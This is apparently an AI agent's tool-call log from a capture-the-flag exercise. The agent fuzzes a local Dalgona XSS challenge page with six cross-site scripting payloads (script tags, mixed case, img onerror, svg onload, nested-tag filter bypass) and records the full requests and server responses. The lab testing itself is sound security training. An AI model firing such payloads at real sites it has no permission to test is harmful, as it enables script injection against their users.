# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpAa1eAgBeypr1X4WX3w5hR7jG
- **Identifier**: xss_payload_probe

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
https: auto
keyword: XSS
max-body-size: 4096
max-requests: 6
method: GET
query: {}
redirect-times: 3
runtime_id: 67b98911-ec82-4aa2-97b9-c044b3960a29
timeout: 10
url: http://127.0.0.1:32810/page?name={{params(payload)}}
variables:
    payload:
        - <script>alert('XSS')</script>
        - <ScRiPt>alert('XSS')</ScRiPt>
        - <img src=x onerror=alert('XSS')>
        - <svg onload=alert('XSS')>
        - <body onload=alert('XSS')>
        - <scr<script>ipt>alert('XSS')</scr</script>ipt>
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 1020,
      "duration_ms": 2199,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "XSS",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 |                     \n  22 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                                                                                                                                                                                                                                                                  ^~~~     \n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"cript\u003ealert()script\u003e\"\u003e\n  24 |                 \u003c/form\u003e\n  25 |             \u003c/div\u003e\n"
      ],
      "path": "/page?name=\u003cscript\u003ealert('XSS')\u003c/script\u003e",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=\u003cscript\u003ealert('XSS')\u003c/script\u003e HTTP/1.1\r\nHost: 127.0.0.1:32810\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 209,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 11:13:20 GMT\r\nContent-Length: 1020\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss11.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"cript\u003ealert()script\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1639809634.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 11:13:20 GMT\r\nContent-Length: 1020\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss11.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"cript\u003ealert()script\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1176,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32810/page?name=\u003cscript\u003ealert('XSS')\u003c/script\u003e"
    },
    {
      "artifact_error": null,
      "body_size": 1020,
      "duration_ms": 2223,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "XSS",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 |                     \n  22 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                                                                                                                                                                                                                                                                  ^~~~     \n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"cRiPt\u003ealert()ScRiPt\u003e\"\u003e\n  24 |                 \u003c/form\u003e\n  25 |             \u003c/div\u003e\n"
      ],
      "path": "/page?name=\u003cScRiPt\u003ealert('XSS')\u003c/ScRiPt\u003e",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=\u003cScRiPt\u003ealert('XSS')\u003c/ScRiPt\u003e HTTP/1.1\r\nHost: 127.0.0.1:32810\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 209,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 11:13:20 GMT\r\nContent-Length: 1020\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss11.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"cRiPt\u003ealert()ScRiPt\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3963352618.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 11:13:20 GMT\r\nContent-Length: 1020\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss11.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"cRiPt\u003ealert()ScRiPt\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1176,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32810/page?name=\u003cScRiPt\u003ealert('XSS')\u003c/ScRiPt\u003e"
    },
    {
      "artifact_error": null,
      "body_size": 0,
      "duration_ms": 19,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "XSS",
      "keyword_match_count": 1,
      "keyword_matches": [
        "   4 | \u003cbody\u003e\r\n   5 | \u003ch1\u003eError response\u003c/h1\u003e\r\n   6 | \u003cp\u003eError code 400.\r\n   7 \u003e \u003cp\u003eMessage: Bad request syntax (\"GET /page?name=\u0026lt;img src=x onerror=alert('XSS')\u0026gt; HTTP/1.1\").\r\n                                                                                     ^~~~                 \n   8 | \u003cp\u003eError code explanation: 400 = Bad request syntax or unsupported method.\r\n   9 | \u003c/body\u003e\r\n  10 | \r\n"
      ],
      "path": "/page?name=\u003cimg src=x onerror=alert('XSS')\u003e",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=\u003cimg src=x onerror=alert('XSS')\u003e HTTP/1.1\r\nHost: 127.0.0.1:32810\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 212,
      "request_truncated": false,
      "response": "\u003chead\u003e\r\n\u003ctitle\u003eError response\u003c/title\u003e\r\n\u003c/head\u003e\r\n\u003cbody\u003e\r\n\u003ch1\u003eError response\u003c/h1\u003e\r\n\u003cp\u003eError code 400.\r\n\u003cp\u003eMessage: Bad request syntax (\"GET /page?name=\u0026lt;img src=x onerror=alert('XSS')\u0026gt; HTTP/1.1\").\r\n\u003cp\u003eError code explanation: 400 = Bad request syntax or unsupported method.\r\n\u003c/body\u003e\r\n\r\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-99018377.txt",
      "response_preview": "\u003chead\u003e\r\n\u003ctitle\u003eError response\u003c/title\u003e\r\n\u003c/head\u003e\r\n\u003cbody\u003e\r\n\u003ch1\u003eError response\u003c/h1\u003e\r\n\u003cp\u003eError code 400.\r\n\u003cp\u003eMessage: Bad request syntax (\"GET /page?name=\u0026lt;img src=x onerror=alert('XSS')\u0026gt; HTTP/1.1\").\r\n\u003cp\u003eError code explanation: 400 = Bad request syntax or unsupported method.\r\n\u003c/body\u003e\r\n\r\n",
      "response_received": true,
      "response_size": 288,
      "response_truncated": false,
      "status_code": 0,
      "transport_error": null,
      "url": "http://127.0.0.1:32810/page?name=\u003cimg src=x onerror=alert('XSS')\u003e"
    },
    {
      "artifact_error": null,
      "body_size": 0,
      "duration_ms": 8,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "XSS",
      "keyword_match_count": 1,
      "keyword_matches": [
        "   4 | \u003cbody\u003e\r\n   5 | \u003ch1\u003eError response\u003c/h1\u003e\r\n   6 | \u003cp\u003eError code 400.\r\n   7 \u003e \u003cp\u003eMessage: Bad request syntax (\"GET /page?name=\u0026lt;svg onload=alert('XSS')\u0026gt; HTTP/1.1\").\r\n                                                                              ^~~~                 \n   8 | \u003cp\u003eError code explanation: 400 = Bad request syntax or unsupported method.\r\n   9 | \u003c/body\u003e\r\n  10 | \r\n"
      ],
      "path": "/page?name=\u003csvg onload=alert('XSS')\u003e",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=\u003csvg onload=alert('XSS')\u003e HTTP/1.1\r\nHost: 127.0.0.1:32810\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 205,
      "request_truncated": false,
      "response": "\u003chead\u003e\r\n\u003ctitle\u003eError response\u003c/title\u003e\r\n\u003c/head\u003e\r\n\u003cbody\u003e\r\n\u003ch1\u003eError response\u003c/h1\u003e\r\n\u003cp\u003eError code 400.\r\n\u003cp\u003eMessage: Bad request syntax (\"GET /page?name=\u0026lt;svg onload=alert('XSS')\u0026gt; HTTP/1.1\").\r\n\u003cp\u003eError code explanation: 400 = Bad request syntax or unsupported method.\r\n\u003c/body\u003e\r\n\r\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1098695542.txt",
      "response_preview": "\u003chead\u003e\r\n\u003ctitle\u003eError response\u003c/title\u003e\r\n\u003c/head\u003e\r\n\u003cbody\u003e\r\n\u003ch1\u003eError response\u003c/h1\u003e\r\n\u003cp\u003eError code 400.\r\n\u003cp\u003eMessage: Bad request syntax (\"GET /page?name=\u0026lt;svg onload=alert('XSS')\u0026gt; HTTP/1.1\").\r\n\u003cp\u003eError code explanation: 400 = Bad request syntax or unsupported method.\r\n\u003c/body\u003e\r\n\r\n",
      "response_received": true,
      "response_size": 281,
      "response_truncated": false,
      "status_code": 0,
      "transport_error": null,
      "url": "http://127.0.0.1:32810/page?name=\u003csvg onload=alert('XSS')\u003e"
    },
    {
      "artifact_error": null,
      "body_size": 0,
      "duration_ms": 23,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "XSS",
      "keyword_match_count": 1,
      "keyword_matches": [
        "   4 | \u003cbody\u003e\r\n   5 | \u003ch1\u003eError response\u003c/h1\u003e\r\n   6 | \u003cp\u003eError code 400.\r\n   7 \u003e \u003cp\u003eMessage: Bad request syntax (\"GET /page?name=\u0026lt;body onload=alert('XSS')\u0026gt; HTTP/1.1\").\r\n                                                                               ^~~~                 \n   8 | \u003cp\u003eError code explanation: 400 = Bad request syntax or unsupported method.\r\n   9 | \u003c/body\u003e\r\n  10 | \r\n"
      ],
      "path": "/page?name=\u003cbody onload=alert('XSS')\u003e",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=\u003cbody onload=alert('XSS')\u003e HTTP/1.1\r\nHost: 127.0.0.1:32810\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 206,
      "request_truncated": false,
      "response": "\u003chead\u003e\r\n\u003ctitle\u003eError response\u003c/title\u003e\r\n\u003c/head\u003e\r\n\u003cbody\u003e\r\n\u003ch1\u003eError response\u003c/h1\u003e\r\n\u003cp\u003eError code 400.\r\n\u003cp\u003eMessage: Bad request syntax (\"GET /page?name=\u0026lt;body onload=alert('XSS')\u0026gt; HTTP/1.1\").\r\n\u003cp\u003eError code explanation: 400 = Bad request syntax or unsupported method.\r\n\u003c/body\u003e\r\n\r\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3446310948.txt",
      "response_preview": "\u003chead\u003e\r\n\u003ctitle\u003eError response\u003c/title\u003e\r\n\u003c/head\u003e\r\n\u003cbody\u003e\r\n\u003ch1\u003eError response\u003c/h1\u003e\r\n\u003cp\u003eError code 400.\r\n\u003cp\u003eMessage: Bad request syntax (\"GET /page?name=\u0026lt;body onload=alert('XSS')\u0026gt; HTTP/1.1\").\r\n\u003cp\u003eError code explanation: 400 = Bad request syntax or unsupported method.\r\n\u003c/body\u003e\r\n\r\n",
      "response_received": true,
      "response_size": 282,
      "response_truncated": false,
      "status_code": 0,
      "transport_error": null,
      "url": "http://127.0.0.1:32810/page?name=\u003cbody onload=alert('XSS')\u003e"
    },
    {
      "artifact_error": null,
      "body_size": 1033,
      "duration_ms": 4288,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "XSS",
      "keyword_match_count": 1,
      "keyword_matches": [
        "  19 |                 \u003cform class=\"box-form\"\u003e\n  20 |                     \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n  21 |                     \n  22 \u003e                     \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                                                                                                                                                                                                                                                                  ^~~~     \n  23 |                     \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"crcript\u003eipt\u003ealert()scrscript\u003eipt\u003e\"\u003e\n  24 |                 \u003c/form\u003e\n  25 |             \u003c/div\u003e\n"
      ],
      "path": "/page?name=\u003cscr\u003cscript\u003eipt\u003ealert('XSS')\u003c/scr\u003c/script\u003eipt\u003e",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "GET /page?name=\u003cscr\u003cscript\u003eipt\u003ealert('XSS')\u003c/scr\u003c/script\u003eipt\u003e HTTP/1.1\r\nHost: 127.0.0.1:32810\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\n\r\n",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 226,
      "request_truncated": false,
      "response": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 11:13:22 GMT\r\nContent-Length: 1033\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss11.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"crcript\u003eipt\u003ealert()scrscript\u003eipt\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1257428797.txt",
      "response_preview": "HTTP/1.0 200 OK\r\nContent-Type: text/html; charset=utf-8\r\nServer: Werkzeug/1.0.1 Python/2.7.18\r\nDate: Mon, 30 Nov 2026 11:13:22 GMT\r\nContent-Length: 1033\r\n\r\n\n    \u003chtml\u003e\n        \u003chead\u003e\n            \u003clink rel=\"shortcut icon\" href=\"static/assets/fav-icon.png\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/style.css\"\u003e\n            \u003clink rel=\"stylesheet\" type=\"text/css\" href=\"static/css/xss/xss11.css\"\u003e\n            \u003ctitle\u003eDalgona - Triangle\u003c/title\u003e\n        \u003c/head\u003e\n\n        \u003carticle class=\"widget widget__login\"\u003e\n        \u003cdiv class=\"widget__content\"\u003e\n            \u003cdiv class=\"box\"\u003e\n                \u003cform class=\"box-form\"\u003e\n                    \u003cimg class=\"text-img\" src=\"static/img/logo5_white.png\"\u003e\n                    \n                    \u003cdiv class=\"solution-text\"\u003e\u003cimg src=\"static/img/cookies/error_triangle.png\" alt=\"Fail\" width=\"150\" height=\"150\"\u003e\u003cbr\u003eOops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of \"XSS\"\u003c/div\u003e\n                    \u003cinput type=text name=name placeholder=\"Enter your name...\" value=\"crcript\u003eipt\u003ealert()scrscript\u003eipt\u003e\"\u003e\n                \u003c/form\u003e\n            \u003c/div\u003e\n        \u003c/div\u003e\n    \u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1189,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32810/page?name=\u003cscr\u003cscript\u003eipt\u003ealert('XSS')\u003c/scr\u003c/script\u003eipt\u003e"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-354422665.txt",
  "request_completed_count": 6,
  "request_count": 6,
  "request_sent_count": 6,
  "response_received_count": 6,
  "status_code_distribution": {
    "0": 3,
    "200": 3
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 6 requests, concurrent=5 ===
[info] [4/6] http://127.0.0.1:32810/page?name=<svg onload=alert('XSS')> -> status=0, body=0 bytes, duration=8ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/6] http://127.0.0.1:32810/page?name=<img src=x onerror=alert('XSS')> -> status=0, body=0 bytes, duration=19ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/6] http://127.0.0.1:32810/page?name=<body onload=alert('XSS')> -> status=0, body=0 bytes, duration=23ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [1/6] http://127.0.0.1:32810/page?name=<script>alert('XSS')</script> -> status=200, body=1020 bytes, duration=2199ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/6] http://127.0.0.1:32810/page?name=<ScRiPt>alert('XSS')</ScRiPt> -> status=200, body=1020 bytes, duration=2223ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/6] http://127.0.0.1:32810/page?name=<scr<script>ipt>alert('XSS')</scr</script>ipt> -> status=200, body=1033 bytes, duration=4288ms, keyword=1, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-354422665.txt
[info] === Batch Request Summary ===
Total: 6, Sent: 6, Responses: 6, Filtered: 0, Transport errors: 0
Status distribution: map[0:3 200:3]

--- Request #1 ---
URL: http://127.0.0.1:32810/page?name=<script>alert('XSS')</script>
Path: /page?name=<script>alert('XSS')</script>
HTTPS: false
Status: 200
Size: 1020 bytes
Duration: 2199ms
request #1 packet (preview):
GET /page?name=<script>alert('XSS')</script> HTTP/1.1
Host: 127.0.0.1:32810
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1639809634.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 11:13:20 GMT
Content-Length: 1020


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="cript>alert()script>">
                </form>
            </div>
        </div>
    </html>

Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="cript>alert()script>">
  24 |                 </form>
  25 |             </div>


--- Request #2 ---
URL: http://127.0.0.1:32810/page?name=<ScRiPt>alert('XSS')</ScRiPt>
Path: /page?name=<ScRiPt>alert('XSS')</ScRiPt>
HTTPS: false
Status: 200
Size: 1020 bytes
Duration: 2223ms
request #2 packet (preview):
GET /page?name=<ScRiPt>alert('XSS')</ScRiPt> HTTP/1.1
Host: 127.0.0.1:32810
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3963352618.txt
Response:
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Mon, 30 Nov 2026 11:13:20 GMT
Content-Length: 1020


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss11.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    
                    <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                    <input type=text name=name placeholder="Enter your name..." value="cRiPt>alert()ScRiPt>">
                </form>
            </div>
        </div>
    </html>

Keyword Match [XSS]:
  19 |                 <form class="box-form">
  20 |                     <img class="text-img" src="static/img/logo5_white.png">
  21 |                     
  22 >                     <div class="solution-text"><img src="static/img/cookies/error_triangle.png" alt="Fail" width="150" height="150"><br>Oops! You did an alert with TypeError: Attempting to change the setter of an unconfigurable property. instead of "XSS"</div>
                                                                                                                                                                                                                                                                  ^~~~     
  23 |                     <input type=text name=name placeholder="Enter your name..." value="cRiPt>alert()ScRiPt>">
  24 |                 </form>
  25 |             </div>


--- Request #3 ---
URL: http://127.0.0.1:32810/page?name=<img src=x onerror=alert('XSS')>
Path: /page?name=<img src=x onerror=alert('XSS')>
HTTPS: false
Status: 0
Size: 0 bytes
Duration: 19ms
request #3 packet (preview):
GET /page?name=<img src=x onerror=alert('XSS')> HTTP/1.1
Host: 127.0.0.1:32810
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-99018377.txt
Response:
<head>
<title>Error response</title>
</head>
<body>
<h1>Error response</h1>
<p>Error code 400.
<p>Message: Bad request syntax ("GET /page?name=&lt;img src=x onerror=alert('XSS')&gt; HTTP/1.1").
<p>Error code explanation: 400 = Bad request syntax or unsupported method.
</body>


Keyword Match [XSS]:
   4 | <body>
   5 | <h1>Error response</h1>
   6 | <p>Error code 400.
